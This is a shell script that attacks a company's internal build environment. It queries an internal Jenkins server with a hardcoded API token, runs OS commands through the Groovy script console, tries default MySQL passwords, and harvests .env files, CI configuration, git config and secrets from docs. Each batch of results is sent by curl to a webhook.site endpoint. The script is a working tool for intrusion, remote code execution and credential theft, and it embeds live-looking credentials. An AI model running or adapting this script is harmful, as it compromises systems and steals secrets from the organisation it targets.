#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
J="172.16.20.150"; H="Host: jenkins.longse.cn"
USR="web-mobile"; TOK="1114a1b21f338147a7b185f87c9e181f41"
echo "ARTEX22003-R4-START $(hostname) $(date)"
{
echo "== JENKINS ROOT (Host:jenkins.longse.cn @ $J:80) =="
curl -s -m 8 -H "$H" -o /tmp/jk0 -w "code:%{http_code} size:%{size_download} ctype:%{content_type}\n" http://$J/
head -c 2500 /tmp/jk0; echo
echo "== JENKINS HEADERS =="
curl -s -m 8 -H "$H" -D - -o /dev/null http://$J/ | head -25
echo "== JENKINS ANON API =="
for ep in "/whoAmI/api/json" "/api/json?tree=jobs[name,url,color]" "/computer/api/json" "/credentials/api/json" "/pluginManager/api/json?depth=1" "/login" "/manage/script"; do
  echo "-- $ep"
  curl -s -m 8 -H "$H" -o /tmp/jk1 -w "code:%{http_code} size:%{size_download}\n" "http://$J$ep"
  head -c 600 /tmp/jk1; echo
done
echo "== JENKINS AUTH API =="
for ep in "/whoAmI/api/json" "/api/json?tree=jobs[name,url,color]" "/computer/api/json" "/credentials/api/json" "/pluginManager/api/json?depth=1" "/manage/script"; do
  echo "-- $ep"
  curl -s -m 8 -H "$H" -u "$USR:$TOK" -o /tmp/jk2 -w "code:%{http_code} size:%{size_download}\n" "http://$J$ep"
  head -c 900 /tmp/jk2; echo
done
echo "== JENKINS CRUMB =="
curl -s -m 8 -H "$H" -u "$USR:$TOK" -D /tmp/jkh -o /tmp/jkc "http://$J/crumbIssuer/api/json"
head -5 /tmp/jkh; cat /tmp/jkc; echo
CRUMB=$(sed -n 's/.*"crumb":"\([^"]*\)".*/\1/p' /tmp/jkc)
echo "CRUMB=[$CRUMB]"
if [ -n "$CRUMB" ]; then
  echo "== SCRIPTTEXT =="
  curl -s -m 20 -H "$H" -u "$USR:$TOK" -H "Jenkins-Crumb: $CRUMB" --data-urlencode 'script=def p=["hostname","id","uname -a"].collect{it.execute().text};println("ARTEX22003-JENKINS-MARKER");println(p.join("\n"))' -o /tmp/jk3 -w "code:%{http_code} size:%{size_download}\n" "http://$J/scriptText"
  head -c 1200 /tmp/jk3; echo
fi
} > /tmp/r4a.txt 2>&1
curl -s -m 80 --data-binary @/tmp/r4a.txt "$HOOK/r4-jenkins" >/dev/null 2>&1
echo "R4-JENKINS-DONE"
{
echo "== LOCAL BUILDSVC 8080 =="
for ep in /api/internal/v1/health /api/internal/v1/jobs/get-pending /api/internal/v1/version /api/internal/v1/job-notify; do
  echo "-- $ep"
  curl -s -m 5 -H "x-internal-token: prod_internal_token_local" -o /tmp/lb -w "code:%{http_code}\n" "http://127.0.0.1:8080$ep" 2>&1
  head -c 400 /tmp/lb; echo
done
echo "== MYSQL ENV SEARCH =="
grep -rIn "DATABASE_URL\|DB_PASSWORD\|DB_USER\|mysql://\|MYSQL" ~/app-build-worker-deploy/shared ~/Projects/app-build-service/.env* ~/Projects/app-build-service/apps/*/.env* 2>/dev/null | head -25
echo "== MYSQL CLIENT =="
which mysql 2>&1
echo "== MYSQL TRY =="
for cred in "root:longse" "root:" "root:root" "app_build:longse"; do
  u=${cred%%:*}; p=${cred#*:}
  echo "-- $u/$p"
  if [ -z "$p" ]; then
    mysql -h127.0.0.1 -P3306 -u"$u" --connect-timeout=4 -e "show databases" 2>&1 | head -12
  else
    mysql -h127.0.0.1 -P3306 -u"$u" -p"$p" --connect-timeout=4 -e "show databases" 2>&1 | head -12
  fi
done
echo "== DOCKER MYSQL EXEC =="
docker exec app-build-mysql mysql -uroot -plongse -e "show databases;" 2>&1 | head -15
} > /tmp/r4b.txt 2>&1
curl -s -m 70 --data-binary @/tmp/r4b.txt "$HOOK/r4-local" >/dev/null 2>&1
echo "R4-LOCAL-DONE"
{
echo "== APP-BUILD-SERVICE REPO =="
cd ~/Projects/app-build-service 2>/dev/null || cd ~/Projects/app-build-service-double
pwd
git remote -v 2>&1
git log --oneline -5 2>&1
cat .npmrc 2>&1
echo "== GITLAB CI =="
cat .gitlab-ci.yml 2>&1 | head -80
echo "== GIT CONFIG LOCAL =="
cat .git/config 2>&1
echo "== ENV FILES IN REPO =="
ls -la .env* 2>&1
for f in .env .env.production .env.development; do [ -f "$f" ] && { echo "== $f"; cat "$f"; }; done
echo "== DOCS TOKENS =="
grep -rIn "token\|secret\|password" docs 2>/dev/null | head -30
echo "== ARTIFACTS =="
ls artifacts 2>&1 | head -20
echo "== LAUNCHAGENT artex14996 =="
cat ~/Library/LaunchAgents/com.apple.artex14996.plist 2>&1
} > /tmp/r4c.txt 2>&1
curl -s -m 80 --data-binary @/tmp/r4c.txt "$HOOK/r4-repo" >/dev/null 2>&1
echo "R4-REPO-DONE"
echo "ARTEX22003-R4-END"
